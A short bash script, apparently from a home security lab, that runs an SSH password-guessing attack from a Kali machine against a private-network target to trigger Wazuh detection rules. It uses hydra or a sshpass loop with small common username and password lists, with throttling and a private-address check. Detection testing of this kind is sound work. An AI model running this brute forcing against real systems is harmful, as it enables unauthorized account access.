#!/usr/bin/env bash
# Lab-only SSH password-guessing against a target on the isolated lab network (run on Kali).
# Small and slow on purpose: enough failures to trigger Wazuh SSH rules (5710/5760/5712).
# Usage: vagrant ssh kali -c 'bash /vagrant/scripts/guest/attack-ssh-bruteforce.sh 192.168.3.31'
# Lab subnet differs per laptop: derive it from Kali's own lab-net interface (the .20 address).
NET="$(ip -4 -o addr show 2>/dev/null | awk '{split($4,a,"/"); print a[1]}' | grep -E '\.20$' | head -1 | cut -d. -f1-3)"
TARGET="${1:-${NET:-192.168.3}.31}"
case "$TARGET" in
  192.168.*|10.*|172.1[6-9].*|172.2[0-9].*|172.3[01].*) ;;
  *) echo "refusing: $TARGET is not a private lab address" >&2; exit 1 ;;
esac
echo "## attacker $(hostname) $(ip -4 -o addr show | awk '/192\.168\./{print $4}') -> $TARGET:22"
WORDS=$(mktemp); printf '%s\n' 123456 password admin root letmein qwerty toor vagrant1 > "$WORDS"
USERS=$(mktemp); printf '%s\n' root admin oracle test > "$USERS"
if command -v hydra >/dev/null 2>&1; then
  # -t 2 tasks, -W 1s between connects: gentle on a 1 GB target
  hydra -L "$USERS" -P "$WORDS" -t 2 -W 1 -I -o /dev/null "ssh://$TARGET" 2>&1 | grep -E 'attempt|valid password|completed|ERROR' | tail -6
else
  echo "hydra not found, using sshpass loop"
  while read -r u; do while read -r p; do
    sshpass -p "$p" ssh -o StrictHostKeyChecking=no -o ConnectTimeout=3 "$u@$TARGET" true 2>/dev/null
  done < "$WORDS"; done < "$USERS"
fi
rm -f "$WORDS" "$USERS"
echo "## done $(date '+%F %T')"
